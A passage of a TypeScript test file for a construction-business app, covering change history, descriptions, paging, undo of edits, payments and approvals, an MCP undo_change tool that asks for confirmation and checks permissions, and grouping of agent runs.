  check(big.history.filter((h) => h.collection === 'people').length === 1200 && new Set(big.history.map((h) => h.change_id)).size === 1 && big.history[0].description === 'Many', 'and they share one change id and description');

  const member = new FakeSupabase();
  member.refuse = adminOnly;
  const mixed: Changes = { upserts: [{ collection: 'people', id: 'p1', data: { id: 'p1' }, sort: 0 }, { collection: 'installedPlugins', id: 'pl1', data: { id: 'pl1' }, sort: 0 }], deletes: [] };
  let refused: unknown = null;
  try { await writeChanges(member.client, 'c1', mixed, { id: 'x' }); } catch (e) { refused = e; }
  check(refused instanceof AdminOnlyRefused && member.row('c1', 'people', 'p1') && !member.row('c1', 'installedPlugins', 'pl1'), 'an admin-only record refused leaves the other rows saved and throws AdminOnlyRefused');

  const old = { rpc: async () => ({ data: null, error: { code: 'PGRST202', message: 'Could not find the function public.save_records' } }) } as unknown as FakeSupabase['client'];
  let outdated: unknown = null;
  try { await writeChanges(old, 'c1', { upserts: [], deletes: [{ collection: '$meta', id: 'plugins' }] }, { id: 'x' }); } catch (e) { outdated = e; }
  check(outdated instanceof DatabaseNeedsUpdate && (outdated as Error).message.includes('npm run db:push'), 'without save_records(), saving says the database needs its migrations');
}

// ── Descriptions (src/core/history/describe.ts) ──────────────────────────────────────────────
{
  const db = seed() as unknown as AnyDb & Db;
  const said = (next: Db) => describeChange(db, next as unknown as AnyDb, diffRecords(db, next as unknown as AnyDb, new Map(), 'test'));
  const job = db.jobs[0];
  const created = buildJob({ name: '2243 Lincoln' });
  check(said({ ...db, jobs: [...db.jobs, created] }) === 'Created job 2243 Lincoln', 'a new record: Created job 2243 Lincoln');
  check(said(setJobCustomer(putJob(db, created), created.id, db.people[0].id)) === 'Created job 2243 Lincoln', 'a new job with its customer link is still one thing');
  check(said({ ...db, jobs: db.jobs.map((j) => (j === job ? { ...j, name: 'Renamed', status: 'Closed', end: '2027-01-01' } : j)) }) === 'Edited 3 fields on job Renamed', 'an edit of 3 fields');
  const ana = db.people[1];
  check(said({ ...db, people: db.people.filter((p) => p !== ana) }) === `Deleted person ${ana.firstName} ${ana.lastName}`, 'a delete names the record');
  check(said({ ...db, companyName: 'New Name Co.' }) === 'Changed the company name', 'a setting: Changed the company name');
  const inv = db.invoices[0];
  const act: Activity = { id: 'a-new', date: '2026-11-28T10:00:00', partyId: '', jobId: inv.jobId, title: '', doc: 'Invoice 7', amount: 0, text: 'Marked as sent by Dana Cole', color: '', invoiceId: inv.id };
  check(said({ ...db, invoices: db.invoices.map((i) => (i === inv ? { ...i, status: 'Sent' as never } : i)), activity: [...db.activity, act], companyName: 'X' }) === 'Invoice 7: Marked as sent by Dana Cole', 'a mixed change with an activity entry is described by it');
  check(said({ ...db, activity: [...db.activity, act, { ...act, id: 'a-2', text: 'Paid' }] }) === 'Invoice 7: Marked as sent by Dana Cole and 1 more', 'two activity entries: the first and 1 more');
  check(/^Changed \d+ records$/.test(said({ ...db, budgetLines: [] })), 'a large change is counted');
}

// ── Reading history (src/core/history/changes.ts, source.ts) ─────────────────────────────────
{
  const db = seed();
  let seq = 0;
  const entry = (r: RecordChange, changeId: string, description: string | null): ResolvedEntry => ({
    ...r, seq: ++seq, at: '2026-11-28T10:00:00Z', by: 'u-1', clientId: null, changeId, description, context: null, who: { name: 'Dana Cole' }, via: { kind: 'person' },
  });
  /** What saving `next` over `prev` leaves in history, newest row first. */
  const saved = (prev: Db, next: Db, changeId: string, description: string | null) =>
    recordChanges(prev as unknown as AnyDb, diffRecords(prev as unknown as AnyDb, next as unknown as AnyDb, new Map(), 't')).map((r) => entry(r, changeId, description)).reverse();

  const job = db.jobs[0];
  const renamed = { ...db, jobs: db.jobs.map((j) => (j === job ? { ...j, name: 'Renamed', status: 'Closed' as never } : j)) };
  const inv = db.invoices[0];
  const act: Activity = { id: 'a-new', date: '2026-11-28T10:00:00', partyId: '', jobId: inv.jobId, title: '', doc: 'Invoice 7', amount: 0, text: 'Marked as sent', color: '', invoiceId: inv.id };
  const sent = { ...renamed, invoices: renamed.invoices.map((i) => (i === inv ? { ...i, status: 'Sent' as never } : i)), activity: [...renamed.activity, act] };
  const schemaRow = entry({ collection: '$schema', recordId: 'collections', op: 'update', before: [], after: ['jobs'] }, 'c-sent', 'Invoice 7: Marked as sent');
  const onlyLog = [entry({ collection: 'activity', recordId: 'a-x', op: 'insert', before: null, after: act }, 'c-log', 'Changed the activity log')];
  const rows = [...onlyLog, schemaRow, ...saved(renamed, sent, 'c-sent', 'Invoice 7: Marked as sent'), ...saved(db, renamed, 'c-rename', null)];
  const changes = groupChanges(rows, db);
  check(changes.map((c) => c.id).join() === 'c-sent,c-rename', 'rows are grouped by change id, newest first');
  check(changes[0].records.map((r) => `${r.collection}:${r.recordId}`).join() === `invoices:${inv.id}`, "a change's records leave out $schema and activity rows");
  check(!changes.some((c) => c.id === 'c-log'), 'a change with only hidden rows is left out');
  check(changes[0].description === 'Invoice 7: Marked as sent', 'a change keeps its saved description');
  check(changes[1].description === 'Edited 2 fields on job Renamed', 'a change saved without a description is described from its record');

  const edit = changes[1].records[0].fields;
  check(JSON.stringify(edit) === JSON.stringify([{ field: 'name', before: job.name, after: 'Renamed' }, { field: 'status', before: job.status, after: 'Closed' }]), 'an edit lists only the fields that changed, before and after');
  const made = buildJob({ name: '2243 Lincoln' });
  const create = fieldChanges(saved(db, putJob(db, made), 'c', null).find((e) => e.collection === 'jobs')!);
  check(create.length === Object.keys(made).length - 1 && create.every((f) => f.before === undefined && f.after === (made as unknown as Record<string, unknown>)[f.field]), 'a create lists every field, with nothing before');
  const ana = db.people[1];
  const del = fieldChanges(saved(db, { ...db, people: db.people.filter((p) => p !== ana) }, 'c', null)[0]);
  check(del.length === Object.keys(ana).length - 1 && del.every((f) => f.after === undefined && f.before === (ana as unknown as Record<string, unknown>)[f.field]), 'a delete lists every field, with nothing after');

  const members = [{ user_id: 'u-1', email: 'Dana@Example.com' }];
  const team = [{ ...db.team[0], email: 'dana@example.com' }];
  check(JSON.stringify(whoOf('u-1', members, team)) === JSON.stringify({ memberId: team[0].id, name: team[0].name }), 'a member is named from the team by their email');
  check(whoOf('u-gone', members, team).name === 'Former member' && whoOf('u-gone', members, team).memberId === undefined, 'someone no longer in the company is a Former member');
  check(viaOf(null, []).kind === 'person', 'no client id: a person in the app');
  check(JSON.stringify(viaOf('c1', [{ client_id: 'c1', name: 'Claude', uri: 'https://claude.ai' }])) === JSON.stringify({ kind: 'agent', clientId: 'c1', name: 'Claude' }) && (viaOf('c2', []) as { name: string }).name === 'An agent', 'a client id: the agent, by name when known');
  check(JSON.stringify(viaOf('c3', [{ client_id: 'c3', name: 'BuildTrack CLI · laptop', uri: CLI_MARKER }])) === JSON.stringify({ kind: 'cli', clientId: 'c3', name: 'laptop' }), "a client registered with the CLI's address: the CLI, named after its connection");
  const dana = { name: 'Dana Cole' };
  const cli = { kind: 'cli', clientId: 'c3', name: 'laptop' } as const;
  check(madeBy({ who: dana, via: { kind: 'person' }, context: null }) === 'Dana Cole · in the app', 'wording: a person, in the app');
  check(madeBy({ who: dana, via: { kind: 'agent', clientId: 'c1', name: 'Claude' }, context: { tool: 'create_job' } }) === 'Claude for Dana Cole', 'wording: an agent, for the person');
  check(madeBy({ who: dana, via: cli, context: { label: 'nightly cost report' } }) === 'CLI · laptop for Dana Cole · nightly cost report', 'wording: the CLI with its label');
  check(madeBy({ who: dana, via: cli, context: { confirmed: 'flag' } }) === 'CLI · laptop for Dana Cole · confirmed with --yes', 'wording: the CLI confirmed with --yes');
}

// ── The Changes page's address and paging (src/core/history/changes.ts) ─────────────────────
{
  const { changesFilter, nextPage, HISTORY_PAGE } = await import('../src/core/history/changes');
  const q = (s: string) => changesFilter(new URLSearchParams(s));
  check(JSON.stringify(q('')) === JSON.stringify({ limit: 50 }) && HISTORY_PAGE === 50, 'no filters in the address: every change, 50 at a time');
  const all = q('by=t-1&via=agent&type=invoices&since=2026-11-01');
  check(all.by === 't-1' && all.via === 'agent' && all.collection === 'invoices' && all.since === new Date(2026, 10, 1).toISOString() && all.limit === 50, "each filter in the address becomes the query's: person, made by, record type, and from the start of the day");
  check(q('via=person').via === 'person' && q('via=cli').via === 'cli' && q('via=robots').via === undefined, 'made by is people, agents or the command line; anything else is no filter');
  check(q('since=yesterday').since === undefined && q('since=2026-13-45').since === undefined && q('by=&type=').by === undefined && q('by=&type=').collection === undefined, 'a day that is not a date, and an empty value, are no filter');

  // a source of 120 rows (seq 120 down to 1) that keeps what it was asked
  type HistoryFilter = ReturnType<typeof changesFilter>;
  const asked: HistoryFilter[] = [];
  const rows = Array.from({ length: 120 }, (_, i) => ({ seq: 120 - i, changeId: `c${120 - i}` }) as ResolvedEntry);
  const source = { list: async (f: HistoryFilter) => (asked.push(f), rows.filter((r) => f.before === undefined || r.seq < f.before).slice(0, f.limit)) };
  const filter = q('type=invoices');
  const first = await nextPage(source, filter, []);
  const second = await nextPage(source, filter, first.entries);
  const third = await nextPage(source, filter, second.entries);
  check(asked[0].before === undefined && asked[1].before === first.entries[49].seq && asked[2].before === second.entries[99].seq, 'each page asks for the rows older than the last seq of the page before');
  check(asked.every((f) => f.collection === 'invoices' && f.limit === 50), 'every page keeps the filters');
  check(first.more && second.more && !third.more && third.entries.length === 120 && new Set(third.entries.map((e) => e.seq)).size === 120, 'pages add up to every row once, and the last says there are no more');
}

// ── Undo (src/core/history/undo.ts, the undo hooks, and the tool undo_change) ────────────────
{
  const db0 = seed();
  const dana = db0.team[0];
  let seq = 10_000;
  /** What history keeps of saving `next` over `prev` as one change, made by `by` (team member `memberId`). */
  const rowsOf = (prev: Db, next: Db, changeId: string, by = 'u-dana', memberId: string | undefined = dana.id): ResolvedEntry[] => {
    const [a, b] = [prev as unknown as AnyDb, next as unknown as AnyDb];
    const c = diffRecords(a, b, new Map(), 't');
    const description = describeChange(a, b, c);
    return recordChanges(a, c).map((r) => ({ ...r, seq: ++seq, at: '2026-11-28T10:00:00Z', by, clientId: null, changeId, description, context: null, who: memberId ? { memberId, name: dana.name } : { name: 'Former member' }, via: { kind: 'person' as const } }));
  };
  const changeOf = (prev: Db, next: Db, by?: string, memberId?: string) => changeToUndo(rowsOf(prev, next, `c${seq}`, by, memberId), next)!;
  const owner: UndoActor = { memberId: 'someone-else', accountId: 'u-boss', admin: true };
  const undo = (db: Db, change: ChangeToUndo, skipConflicts = false) => planUndo(db, change, owner, { skipConflicts });
  /** The data as JSON, each list sorted by id and keys in order: undo promises the records, not their place in the list. */
  const norm = (db: Db) => JSON.stringify(Object.fromEntries(Object.keys(db).sort().map((k) => {
    const v = (db as unknown as Record<string, unknown>)[k];
    return [k, Array.isArray(v) ? [...v].sort((x, y) => (String(x.id) < String(y.id) ? -1 : 1)) : v];
  })), (_k, x) => (x && typeof x === 'object' && !Array.isArray(x) ? Object.fromEntries(Object.keys(x).sort().map((k) => [k, x[k]])) : x));
  const back = (db: Db, change: ChangeToUndo, to: Db, what: string) => {
    const plan = undo(db, change);
    check(!plan.refused && !plan.conflicts.length && norm(plan.next) === norm(to), what);
    return plan;
  };

  // an edit, a create and a delete each put back the exact earlier data
  const job = db0.jobs[0];
  const moved = putJob(db0, { ...job, address: '1 New Street' });
  const editPlan = back(moved, changeOf(db0, moved), db0, 'undo of an edit restores the exact earlier data');
  const made = putJob(db0, buildJob({ name: '2243 Lincoln' }));
  back(made, changeOf(db0, made), db0, 'undo of a create removes the record');
  const ana = db0.people[1];
  const gone = { ...db0, people: db0.people.filter((p) => p !== ana) };
  const delPlan = back(gone, changeOf(db0, gone), db0, 'undo of a delete brings the record back exactly');
  check(delPlan.next.people.at(-1) === changeOf(db0, gone).records[0].before, 'a record brought back goes at the end of its list');
  check(undoDescription({ description: 'Edited address on job X' }) === 'Undo: Edited address on job X', 'an undo is described "Undo: <description>"');

  // a record changed afterwards is in conflict and left byte for byte; with skipConflicts the rest goes back
  const addressChange = changeOf(db0, moved);
  const renamed = putJob(moved, { ...moved.jobs.find((j) => j.id === job.id)!, name: 'Renamed since' });
  const blocked = undo(renamed, addressChange);
  check(blocked.conflicts.length === 1 && blocked.conflicts[0].key.id === job.id && blocked.conflicts[0].why === 'changed since' && blocked.restored.length === 0, 'a record edited after the change is reported in conflict');
  check(blocked.next === renamed && JSON.stringify(blocked.next.jobs.find((j) => j.id === job.id)) === JSON.stringify(renamed.jobs.find((j) => j.id === job.id)), 'and with conflicts nothing is undone: the record is left byte for byte as it was');
  const withPerson = putPerson(moved, buildPerson({ firstName: 'Check', lastName: 'Address' }));
  const both = changeOf(db0, withPerson);
  const rest = undo(putJob(withPerson, { ...withPerson.jobs.find((j) => j.id === job.id)!, name: 'Renamed since' }), both, true);
  check(rest.conflicts.length === 1 && rest.restored.some((k) => k.collection === 'people') && rest.next.jobs.find((j) => j.id === job.id)!.name === 'Renamed since' && rest.next.people.length === db0.people.length, 'with skipConflicts the rest is undone and the record in conflict keeps its later edit');

  // idempotent; and an undo is a change that can be undone
  check(undo(editPlan.next, addressChange).restored.length === 0 && undo(editPlan.next, addressChange).conflicts.length === 0, 'planUndo run again after applying returns no records to restore');
  const undone = changeOf(moved, editPlan.next);
  back(editPlan.next, undone, moved, 'undoing an undo returns the data to the state after the original change');

  // who may undo
  const member: UndoActor = { memberId: db0.team[1].id, accountId: 'u-sam', admin: false };
  check(whyNotUndoBy(addressChange, member).includes(dana.name) && planUndo(moved, addressChange, member, { skipConflicts: false }).next === moved, "a member can't undo another member's change, and is told who made it");
  check(whyNotUndoBy(addressChange, owner) === '', 'an owner or admin can undo anyone\'s change');
  check(whyNotUndoBy(addressChange, { memberId: dana.id, admin: false }) === '' && whyNotUndoBy(addressChange, { accountId: 'u-dana', admin: false }) === '', 'a member can undo their own change, made in the app or through their agent');
  const pluginsOff = { ...db0, plugins: { off: ['buildtrack.bids'], roles: {} } };
  const offChange = changeOf(db0, pluginsOff);
  check(whyNotUndoBy(offChange, { memberId: dana.id, admin: false }).includes('owners and admins') && !undo(pluginsOff, offChange).refused && undo(pluginsOff, offChange).next.plugins === undefined, 'admin-only records: only owners and admins undo them, even the person who made the change');

  // payments: the payment goes, and the invoice is open or paid as the remaining payments say
  const inv = db0.invoices.find((i) => i.status === 'Sent' && invoiceMoney(db0, i).balance > 2 && !invoicePayments(db0, i.id).length)!;
  const owed = invoiceMoney(db0, inv).balance;
  const pay = (d: Db, amount: number) => recordPayment(d, { invoiceId: inv.id, amount, date: '2026-11-28', method: 'Check', reference: '', notes: '' });
  const paidAll = pay(db0, owed);
  check(paidAll.invoices.find((i) => i.id === inv.id)!.status === 'Paid', `(a payment of ${owed} pays ${invoiceLabel(inv)} in full)`);
  const full = back(paidAll, changeOf(db0, paidAll), db0, 'payments: undoing a payment removes it and puts the invoice back to Sent with the same amount owed');
  check(invoiceMoney(full.next, full.next.invoices.find((i) => i.id === inv.id)!).balance === owed, 'payments: the same amount is owed as before');
  const part = pay(db0, 1);
  const rest2 = pay(part, owed - 1);
  const p1 = changeOf(db0, part);
  const settled = undo(rest2, p1);
  const after = settled.next.invoices.find((i) => i.id === inv.id)!;
  check(!settled.conflicts.length && after.status === 'Sent' && invoiceMoney(settled.next, after).paid === owed - 1, 'payments: undoing an earlier payment reopens a paid invoice from the payments that remain');
  const bill = db0.bills.find((b) => b.status === 'Open' && billMoney(db0, b).balance > 0)!;
  const billPaid = recordBillPayment(db0, { billId: bill.id, amount: billMoney(db0, bill).balance, date: '2026-11-28', method: 'Check', reference: '', notes: '' });
  back(billPaid, changeOf(db0, billPaid), db0, 'payments: undoing a bill payment removes it and the bill is Open again');

  // budget approval: refused while an invoice bills it; otherwise back to Sent with its declined alternates and the job total
  const sentBudget = db0.budgets.find((b) => b.status === 'Sent' && b.kind === 'Proposal')!;
  const alts = openAlternates(db0, sentBudget).map((b) => b.id);
  const approved = approveBudget(db0, sentBudget.id, { signedBy: 'Pat', date: '2026-11-28', declineIds: alts });
  check(approved.budgets.find((b) => b.id === sentBudget.id)!.status === 'Approved', `(${budgetLabel(sentBudget)} approved, ${alts.length} alternates declined)`);
  const approval = changeOf(db0, approved);
  const unapproved = back(approved, approval, db0, 'budget approval: undo puts the budget back to Sent, the declined alternates back, and the job total as it was');
  check(alts.every((id) => unapproved.next.budgets.find((b) => b.id === id)!.status === 'Sent'), 'budget approval: the alternates declined in that change are Sent again');
  const billedOn = createInvoice(approved, sentBudget.jobId, sentBudget.partyId);
  const refusedApproval = undo(billedOn, approval);
  check(refusedApproval.refused.includes('is billed on Invoice') && refusedApproval.next === billedOn, `budget approval: refused while an invoice bills it ("${refusedApproval.refused}")`);
  const jobEdited = putJob(approved, { ...approved.jobs.find((j) => j.id === sentBudget.jobId)!, name: 'Renamed after signing' });
  const recomputed = undo(jobEdited, approval, true);
  const rollup = jobRollup(recomputed.next, sentBudget.jobId);
  check(recomputed.next.budgets.find((b) => b.id === sentBudget.id)!.status === 'Sent' && (rollup.approvedCount === 0 || recomputed.next.jobs.find((j) => j.id === sentBudget.jobId)!.total === Math.round(rollup.contract.price)), 'budget approval: with the job in conflict, its total is recomputed from the budgets still approved');

  // status moves: an earlier status that takes no payments is refused while payments remain
  const billJob = bill.jobId;
  const drafted = editBill(createBill(db0, billJob, bill.vendorId, 'bill-undo'), 'bill-undo', (b) => ({ lines: b.lines.map((l) => ({ ...l, amount: 500 })) }));
  const opened = setBillStatus(drafted, 'bill-undo', 'Open');
  const openChange = changeOf(drafted, opened);
  const paidOn = recordBillPayment(opened, { billId: 'bill-undo', amount: 100, date: '2026-11-28', method: 'Check', reference: '', notes: '' });
  const moveBack = undo(paidOn, openChange);
  const why = whyNotMoveBill(paidOn, paidOn.bills.find((b) => b.id === 'bill-undo')!, 'Draft');
  check(moveBack.refused === why && moveBack.next === paidOn, `status moves: undoing "approved to pay" is refused while payments exist, in whyNotMoveBill's words ("${why}")`);
  check(!undo(opened, openChange).refused, 'status moves: without payments it goes back to draft');
  const invJob = sentBudget.jobId;
  const newInv = editInvoice(createInvoice(approved, invJob, sentBudget.partyId, 'inv-undo'), 'inv-undo', (i) => ({ progress: Object.fromEntries(approved.budgetLines.filter((l) => l.budgetId === sentBudget.id).slice(0, 1).map((l) => [l.id, 50])) }));
  const sentInv = setInvoiceStatus(newInv, 'inv-undo', 'Sent');
  const paidInv = recordPayment(sentInv, { invoiceId: 'inv-undo', amount: 5, date: '2026-11-28', method: 'Check', reference: '', notes: '' });
  const sendChange = changeOf(newInv, sentInv);
  check(undo(paidInv, sendChange).refused.includes('has payments recorded; remove them before moving it back to draft'), 'status moves: undoing "marked as sent" is refused while payments exist on the invoice');
  check(notUndone(sendChange).includes('unsent'), 'undoing "marked as sent" says nothing is unsent, only the record');

  // creating a numbered document: removed only while unchanged, and its number may be reused
  const invCreated = createInvoice(approved, invJob, sentBudget.partyId, 'inv-num');
  const number = invCreated.invoices.find((i) => i.id === 'inv-num')!.number;
  const createChange = changeOf(approved, invCreated);
  const removed = back(invCreated, createChange, approved, 'creating a numbered document: undo removes it while unchanged');
  check(nextInvoiceNumber(removed.next, invJob) === number, `and its number (${number}) is free again`);
  const retitled = editInvoice(invCreated, 'inv-num', () => ({ title: 'Changed since' }));
  check(undo(retitled, createChange).conflicts.some((c) => c.key.id === 'inv-num') && undo(retitled, createChange, true).next.invoices.some((i) => i.id === 'inv-num'), 'creating a numbered document: once changed, it is in conflict and stays');

  // bid award: refused once its bill is approved; otherwise its draft bill goes with it
  const bid = db0.bids.find((b) => !whyNotAward(db0, b.id))!;
  const awarded = awardBid(db0, bid.id, true, 'bill-award');
  const award = changeOf(db0, awarded);
  back(awarded, award, db0, 'bid award: undo puts the bids and package back and removes the draft bill');
  const approvedBill = setBillStatus(awarded, 'bill-award', 'Open');
  check(undo(approvedBill, award).refused.includes('can no longer be undone'), 'bid award: refused once its bill is approved (canUnaward)');
  const billEdited = editBill(awarded, 'bill-award', () => ({ notes: 'Checked against their invoice' }));
  const withEdit = undo(billEdited, award, true);
  check(withEdit.conflicts.some((c) => c.key.id === 'bill-award') && !withEdit.next.bills.some((b) => b.id === 'bill-award') && withEdit.next.bids.find((b) => b.id === bid.id)!.status !== 'Awarded', 'bid award: the draft bill goes with the award even when edited since');

  // deleting a contact: everything tidied in that change comes back
  const vendor = db0.accounts.find((a) => db0.bids.some((b) => b.vendorId === a.id && b.status !== 'Awarded') && db0.jobLinks.some((l) => l.partyId === a.id))!;
  const kernel: Db = { ...db0, accounts: db0.accounts.filter((a) => a.id !== vendor.id), memberships: db0.memberships.filter((m) => m.accountId !== vendor.id), jobLinks: db0.jobLinks.filter((l) => l.partyId !== vendor.id) };
  const deleted = [...CORE_AREAS, ...PLUGIN_BASES].reduce((d, p) => (p.removeParty ? p.removeParty(d, vendor.id) : d), kernel);
  const delVendor = changeOf(db0, deleted);
  check(delVendor.records.length > 3, `(deleting ${vendor.name} touched ${delVendor.records.length} records)`);
  const restoredVendor = back(deleted, delVendor, db0, 'deleting a contact: undo brings it back with its job links, memberships, bids and everything tidied');
  check(JSON.stringify(restoredVendor.next.jobLinks.filter((l) => l.partyId === vendor.id).map((l) => l.id).sort()) === JSON.stringify(db0.jobLinks.filter((l) => l.partyId === vendor.id).map((l) => l.id).sort()), 'deleting a contact: the same job links');

  // describedAs: the app's own words reach the save
  const words = describedAs({ ...moved }, 'Undo: moved');
  check(describeChange(db0 as unknown as AnyDb, words as unknown as AnyDb, diffRecords(db0 as unknown as AnyDb, words as unknown as AnyDb, new Map(), 't')) === 'Undo: moved', 'a change given its words (describedAs) is saved with them');

  // a change of more than a page of rows is read page by page
  const many: ResolvedEntry[] = Array.from({ length: 2500 }, (_, i) => ({ ...rowsOf(db0, moved, 'big')[0], seq: 2500 - i, recordId: `t${i}` }));
  const pages = await readChange({ list: async ({ before, limit }) => many.filter((e) => before === undefined || e.seq < before).slice(0, limit) }, 'big');
  check(pages.length === 2500, 'readChange reads a change of 2,500 rows in pages');

  // timing: planUndo on a change of 2,000 records
  const manyPeople = Array.from({ length: 2000 }, (_, i) => buildPerson({ firstName: `Person ${i}` }));
  const bigDb = { ...db0, people: [...db0.people, ...manyPeople] };
  const bigChange = changeOf(db0, bigDb);
  const t0 = performance.now();
  const bigPlan = undo(bigDb, bigChange);
  const ms = performance.now() - t0;
  check(bigPlan.restored.length === 2000 && ms < 200, `planUndo on a change of 2,000 records: ${ms.toFixed(1)} ms (bar 200 ms)`);
}

// ── undo_change through a real MCP client ────────────────────────────────────────────────────
{
  const st = await cloudStore({ ...store.db, plugins: undefined });
  const fake = st.cloud!;
  fake.by = 'u-dana';
  const c = await connect(st);
  const inv = st.db.invoices.find((i) => i.status === 'Sent' && invoiceMoney(st.db, i).balance > 2)!;
  const owedBefore = invoiceMoney(st.db, inv).balance;
  await call(c, 'record_payment', { invoiceId: inv.id, amount: owedBefore, date: '2026-11-28', method: 'Check', confirmed: true });
  const payChange = fake.history.at(-1)!.change_id;
  check(st.db.invoices.find((i) => i.id === inv.id)!.status === 'Paid', '(record_payment paid the invoice in full)');
  const asked = await call(c, 'undo_change', { changeId: payChange });
  check(asked.data?.needsConfirmation && asked.data.change.includes('Removes payment of $') && asked.data.change.includes(`Puts invoice ${inv.number} back as it was`) && st.db.payments.length === store.db.payments.length + 1, `undo_change asks first, saying what goes back ("${asked.data?.change}")`);
  const done = await call(c, 'undo_change', { changeId: payChange, confirmed: true });
  const now = st.db.invoices.find((i) => i.id === inv.id)!;
  check(done.data?.description?.startsWith('Undo: ') && now.status === 'Sent' && invoiceMoney(st.db, now).balance === owedBefore && st.db.payments.length === store.db.payments.length, 'undo_change with confirmation removes the payment; the invoice is Sent with the same amount owed');
  const undoRows = fake.history.filter((h) => h.description === done.data?.description);
  check(undoRows.length > 0 && undoRows.every((h) => h.context?.tool === 'undo_change' && h.change_id === undoRows[0].change_id), 'the undo is one ordinary change in history, by undo_change');
  await call(c, 'undo_change', { changeId: undoRows[0].change_id, confirmed: true });
  check(st.db.invoices.find((i) => i.id === inv.id)!.status === 'Paid' && st.db.payments.length === store.db.payments.length + 1, 'undo_change on the undo brings the payment back and the invoice is Paid again');
  check((await call(c, 'undo_change', { changeId: undoRows[0].change_id, confirmed: true })).error.includes('Nothing to undo'), 'an undo already undone has nothing left to undo');

  const job = st.db.jobs[1];
  await call(c, 'update_job', { jobId: job.id, address: '9 Conflict Way' });
  const addressChange = fake.history.at(-1)!.change_id;
  await call(c, 'update_job', { jobId: job.id, name: 'Renamed since' });
  const conflict = await call(c, 'undo_change', { changeId: addressChange, confirmed: true });
  check(conflict.error.includes(`job ${job.name}: changed since`) && st.db.jobs.find((j) => j.id === job.id)!.name === 'Renamed since', 'undo_change refuses a change whose records changed since, lists them, and changes nothing');
  check((await call(c, 'undo_change', { changeId: 'nope' })).error.includes('No change'), 'undo_change on an unknown id says where ids come from');
  const sam = await connect(st, { user: { email: 'sam@example.com', name: 'Sam' } });
  check((await call(sam, 'undo_change', { changeId: payChange })).error.includes('Only the person who made a change'), "undo_change refuses someone else's change before anyone is asked");
  const askedInForm: string[] = [];
  const form = await connect(st, { modern: true, elicit: 'decline', asked: askedInForm });
  const declined = await call(form, 'undo_change', { changeId: payChange });
  check(askedInForm[0]?.startsWith('Undo "') && declined.data?.changed === false && st.db.invoices.find((i) => i.id === inv.id)!.status === 'Paid', 'undo_change asks in a form where the client has one; declining changes nothing');
}

// ── Agent runs (src/core/history/changes.ts groupRuns, undo.ts readRun and planUndoRun, the tool undo_run) ──
{
  const { groupRuns, parseRunId, runId, RUN_GAP_MINUTES } = await import('../src/core/history/changes');
  const { changesToUndo, planUndoRun, readRun, runSummary, runUndoDescription } = await import('../src/core/history/undo');
  type Change = ReturnType<typeof groupChanges>[number];
  type Run = ReturnType<typeof groupRuns>[number];
  type Via = ResolvedEntry['via'];
  type Filter = Parameters<typeof readRun>[0] extends { list(f: infer F): unknown } ? F : never;
  const db0 = seed();
  const dana = db0.team[0];
  const claude: Via = { kind: 'agent', clientId: 'claude', name: 'Claude' };
  const cli: Via = { kind: 'cli', clientId: 'cli-laptop', name: 'laptop' };
  const person: Via = { kind: 'person' };
  const T0 = Date.parse('2026-11-28T17:00:00Z');
  const at = (min: number) => new Date(T0 + min * 60_000).toISOString();

  // grouping (changes newest first, as groupChanges gives them)
  const change = (id: string, min: number, via: Via, by = 'u-dana'): Change => ({ id, at: at(min), who: { memberId: dana.id, name: dana.name }, by, via, description: id, context: null, records: [] });
  const shape = (runs: Run[]) => runs.map((r) => r.changes.map((c) => c.id).join('+')).join(' | ');
  check(shape(groupRuns([change('b', 10, claude), change('a', 0, claude)])) === 'b+a' && RUN_GAP_MINUTES === 30, 'two agent changes 10 minutes apart are one run');
  check(shape(groupRuns([change('b', 45, claude), change('a', 0, claude)])) === 'b | a', 'two agent changes 45 minutes apart are two runs');
  check(shape(groupRuns([change('d', 15, cli), change('c', 10, claude), change('b', 5, cli), change('a', 0, claude)])) === 'd+b | c+a', 'changes by two connections interleaved in time are two runs');
  check(shape(groupRuns([change('c', 20, claude), change('p', 10, person), change('a', 0, claude)])) === 'c+a', "a person's change between two agent changes neither breaks the run nor joins it");
  check(shape(groupRuns([change('b', 5, claude, 'u-sam'), change('a', 0, claude)])) === 'b | a', 'one connection working for two people makes two runs');
  const [three] = groupRuns([change('c', 20, claude), change('b', 10, claude), change('a', 0, claude)]);
  check(three.id === runId('claude', 'u-dana', 'a') && three.start === at(0) && three.end === at(20) && three.via.kind === 'agent' && three.who.name === dana.name, 'a run has its connection, person, start and end, and an id from its oldest change');
  check(JSON.stringify(parseRunId(three.id)) === JSON.stringify({ clientId: 'claude', by: 'u-dana', changeId: 'a' }) && parseRunId('nonsense') === undefined, 'a run id splits back into connection, person and change');

  // history rows of real changes, made through `via` by Dana (or `by`) at minute `min`
  let seq = 50_000;
  const rowsOf = (prev: Db, next: Db, changeId: string, min: number, via: Via = claude, by = 'u-dana'): ResolvedEntry[] => {
    const [a, b] = [prev as unknown as AnyDb, next as unknown as AnyDb];
    const c = diffRecords(a, b, new Map(), 't');
    const description = describeChange(a, b, c);
    return recordChanges(a, c).map((x) => ({ ...x, seq: ++seq, at: at(min), by, clientId: via.kind === 'person' ? null : via.clientId, changeId, description, context: null, who: { memberId: dana.id, name: dana.name }, via }));
  };
  /** A history source over `all`, as the database answers: by change, by client, before or after a seq. */
  const asked: Filter[] = [];
  const sourceOf = (all: ResolvedEntry[]) => ({
    list: async (f: Filter) => {
      asked.push(f);
      const hit = all.filter((e) => (!f.changeId || e.changeId === f.changeId) && (!f.clientId || e.clientId === f.clientId) && (f.before === undefined || e.seq < f.before) && (f.after === undefined || e.seq > f.after));
      return hit.sort((x, y) => (f.after === undefined ? y.seq - x.seq : x.seq - y.seq)).slice(0, f.limit);
    },
  });
  const newestFirst = (rows: ResolvedEntry[]) => [...rows].sort((a, b) => b.seq - a.seq);
  const norm = (db: Db) => JSON.stringify(Object.fromEntries(Object.keys(db).sort().map((k) => {
    const v = (db as unknown as Record<string, unknown>)[k];
    return [k, Array.isArray(v) ? [...v].sort((x, y) => (String(x.id) < String(y.id) ? -1 : 1)) : v];
  })), (_k, x) => (x && typeof x === 'object' && !Array.isArray(x) ? Object.fromEntries(Object.keys(x).sort().map((k) => [k, x[k]])) : x));
  const owner: UndoActor = { memberId: 'someone-else', accountId: 'u-boss', admin: true };

  // a run of three changes: Claude adds a person, renames a job, then adds a phone number to the person
  const job = db0.jobs[0];
  const contact = buildPerson({ firstName: 'Sam', lastName: 'Glazier' });
  const s1 = putPerson(db0, contact);
  const s2 = putJob(s1, { ...job, name: 'Renamed by the agent' });
  const s3 = putPerson(s2, { ...contact, phone: '555-0199' });
  // around it, in time order (as seq is): an earlier and a later run of Claude's, the CLI meanwhile, and Dana in the app
  const timeline = [
